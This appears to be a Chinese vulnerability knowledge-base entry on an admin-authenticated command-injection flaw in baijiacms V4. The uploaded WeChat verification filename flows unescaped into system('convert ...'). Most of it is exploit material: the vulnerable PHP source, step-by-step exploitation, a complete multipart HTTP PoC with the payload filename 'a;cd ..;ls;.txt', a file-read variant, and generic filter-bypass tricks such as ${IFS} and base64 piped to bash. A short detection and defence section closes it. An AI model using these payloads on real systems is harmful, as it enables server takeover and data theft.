---
id: web-php-rce-baijiacms-weixin-upload-filename-command-injection
title: baijiacms 微信授权文件上传文件名进 file_save 的 system('convert ...')：txt 后缀约束下用分号注入命令，cd .. 绕过斜杠限制
type: scenario
domain: web
path: web/php/rce
technique: baijiacms-file-save-upload-filename-command-injection
aliases:
- baijiacms 上传文件名命令注入
- weixin_verify_file 命令注入
- file_save 文件名注入
- convert system 注入 上传
- cd .. 绕过斜杠
tags:
- php
- baijiacms
- command-injection
- file-upload
- filename
- convert
- cms
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V856
  verified_at: '2026-11-16T11:25:39+08:00'
  notes: 已对照原文全文与截图核对：setting.php 仅校验扩展名==txt（strtolower 后）并把原始文件名作为 WEB_ROOT 路径传入 file_save；sink system('convert'....)、quality_command 含前导空格、image_compress_openscale 开关均与截图一致；cd .. 绕斜杠技巧源自 N1CTF2018 eating_cms，原文无 baijiacms 上最终命令执行回显截图，维持 medium；需管理员会话
---

## 一句话结论

baijiacms 微信设置页的授权文件上传只校验扩展名为 `txt`，原始文件名 `$_FILES['weixin_verify_file']['name']` 未做任何 shell 转义就作为 `$file_full_path` 传入 `file_save()`，后者在开启图片压缩时执行 `system('convert'.$quality_command.' '.$file_full_path.' '.$file_full_path)`；把文件名构造成以 `.txt` 结尾、含 `;`/空格/`&` 的 `a;cd ..;ls;.txt` 这类形式，即可在服务器上执行任意命令（命令输出随 HTTP 响应回显）。

## 原理

- **sink**（includes/baijiacms/common.inc.php 的 `file_save`）：文件移动成功后，若后台开启了图片压缩：

  ```php
  if (!empty($settings['image_compress_openscale'])) {
      $scal = $settings['image_compress_scale'];
      $quality_command = '';
      if (intval($scal) > 0) {
          $quality_command = ' -quality ' . intval($scal);
      }
      system('convert' . $quality_command . ' ' . $file_full_path . ' ' . $file_full_path);
  }
  ```

  `$file_full_path` 由上传入口原样拼出，未使用 `escapeshellarg`/`escapeshellcmd`，也没有引号包裹；文件名中的 `;`、`&`、空格、`$()`、反引号都会被 `/bin/sh` 解释为命令分隔符/替换。
- **可控输入如何到达 sink**（system/weixin/class/web/setting.php 的微信设置提交分支）：

  ```php
  if (!empty($_FILES['weixin_verify_file']['tmp_name'])) {
      $file = $_FILES['weixin_verify_file'];
      $extention = pathinfo($file['name'], PATHINFO_EXTENSION);
      $extention = strtolower($extention);
      if ($extention == 'txt') {
          ...
          file_save($file['tmp_name'], $file['name'], $extention,
                    WEB_ROOT . '/' . $file['name'], WEB_ROOT . '/' . $file['name'], false);
          ...
      } else {
          message('不允许上传除txt结尾以外的文件');
      }
  }
  ```

  服务端唯一的校验是 `pathinfo($file['name'], PATHINFO_EXTENSION) == 'txt'`；`$_FILES` 的 `name` 来自 multipart 请求头 `filename="..."`，攻击者直接构造请求即可完全控制，不需要经过浏览器文件选择框的字符限制。
- **为什么文件名能带上 shell 命令**：`pathinfo('a;cd ..;ls;.txt', PATHINFO_EXTENSION)` 返回 `txt`，校验通过；文件名中的 `;`、空格、`&` 在 Linux 文件系统里都是合法字符，`move_uploaded_file` 能成功落盘，随后同一字符串进入 `system()`：
  `convert ... /webroot/a;cd ..;ls;.txt /webroot/a;cd ..;ls;.txt`
  shell 依次执行 `convert ...`（报错不影响后续）、`cd ..`、`ls` 等注入命令。
- **为什么不能直接用 `/` 和 `cd ..` 的作用**：`$file_full_path = WEB_ROOT.'/'.$file['name']`，文件名中的 `/` 会被当成目录分隔符，`move_uploaded_file` 因中间目录不存在而失败，`file_save` 在 `system()` 之前返回错误。因此命令里不能出现绝对路径；用 `cd ..` 逐级上跳（每级不需要斜杠），再执行 `ls`/`cat <文件名>` 即可在不含 `/` 的情况下读文件、执行命令。该技巧来自文件名进入 `system()` 且禁止斜杠的同类 CTF 场景（如 N1CTF 2018 eating_cms）。
- **前置开关**：`image_compress_openscale` 决定是否执行 `system()`，需在后台「商城设置 → 附件设置」中把「图片压缩比例」设为「开启」（`op=netattach` 保存时该字段为 `intval($_GPC['image_compress_openscale'])`）。开关未开启时只有文件上传，无命令执行。

## 触发条件

- 目标为 baijiacms V4，攻击者已登录后台管理员（微信设置为后台 `mod=site&act=weixin&do=setting`，对应 system/weixin 模块）。
- 后台已开启图片压缩（`image_compress_openscale` 非空），服务端存在 ImageMagick `convert`。
- `WEB_ROOT` 对 Web 进程可写，上传文件名不含 `/` 时能成功落盘。
- 通过 multipart 直接构造请求（`filename` 可为 `;`、空格等字符），不能依赖浏览器文件对话框。

## 利用步骤

1. 登录后台，确认「附件设置 → 图片压缩比例」为开启状态。
2. 打开「微信设置」，用普通 txt 文件提交一次「授权文件」，抓取 `POST /index.php?mod=site&act=weixin&do=setting&beid=2` 的 multipart 请求（含 `token` 等表单字段）。
3. 修改 multipart 文件中 `Content-Disposition: form-data; name="weixin_verify_file"; filename="a;cd ..;ls;.txt"`，文件内容随意（仍需 `Content-Type` 等正常头）。
4. 提交后观察响应：`system()` 的 stdout 直接写入页面，能看到 `ls` 结果；把命令换成 `cd ..;cd ..;cat <目标文件>` 即可读取站点上级任意可读文件，或执行反弹 shell 命令。
5. 若目标目录层级不确定，可先用 `a;cd ..;pwd;.txt`、逐步叠加 `cd ..` 探查。

## PoC

```http
POST /baijiacms4/index.php?mod=site&act=weixin&do=setting&beid=2 HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="weixin_verify_file"; filename="a;cd ..;ls;.txt"
Content-Type: text/plain

x
------b
Content-Disposition: form-data; name="token"

<表单 token>
------b--
```

`file_save()` 实际执行：

```text
convert -quality 100 /path/to/webroot/a;cd ..;ls;.txt /path/to/webroot/a;cd ..;ls;.txt
```

`cd ..` 与 `ls` 由 shell 执行，`ls` 输出出现在 HTTP 响应中。读文件时用同样不含 `/` 的写法，例如 `a;cd ..;cd ..;cat flag.txt;.txt`（以 `cd` 逐级移动代替路径分隔符）。

## 变体与关联

- **同一 sink 的另一条入口**：附件接口 `mod=site&act=public&do=file&op=fetch` 的 `url` 扩展名经 `pathinfo` 取整段后也会进入同一 `system()`，可用 `;` 与 `${IFS}` 注入，见 [[web-php-rce-baijiacms-filesave-extension-command-injection]]。
- **同一 sink 的文件写入后果**：`fetch_net_file_upload` 远程抓取可写任意后缀文件到 Web 目录，见 [[web-generic-file-upload-baijiacms-fetch-net-file-upload-arbitrary-extension]]。
- **通用技巧**：文件名注入时若禁止 `/`，用 `cd ..` 逐级跳转；若禁止空格，用 `${IFS}`、`$IFS$9`；命令先 Base64 再 `echo${IFS}<b64>|base64${IFS}-d|bash` 绕过关键字与引号限制。
- **审计要点**：搜索 `system(`/`exec(`/`popen(`，回溯参数中是否含上传文件名；`move_uploaded_file` 与命令执行共用同一路径变量时，文件名即命令注入点。

## 检测与防御

- 检测：上传请求 `filename` 含 `;`、`&`、空格、`$(`、反引号等 shell 元字符；响应页面出现命令输出（目录列表、uid 等）；`WEB_ROOT` 下出现带分号的文件名。
- 防御：`system()` 参数全部经 `escapeshellarg()`；上传文件重命名为 `随机串.白名单后缀`，原始文件名只入库不参与路径/命令拼接；关闭图片压缩或改用 PHP 原生图像库；`attachment/` 与站点目录禁止脚本解析。
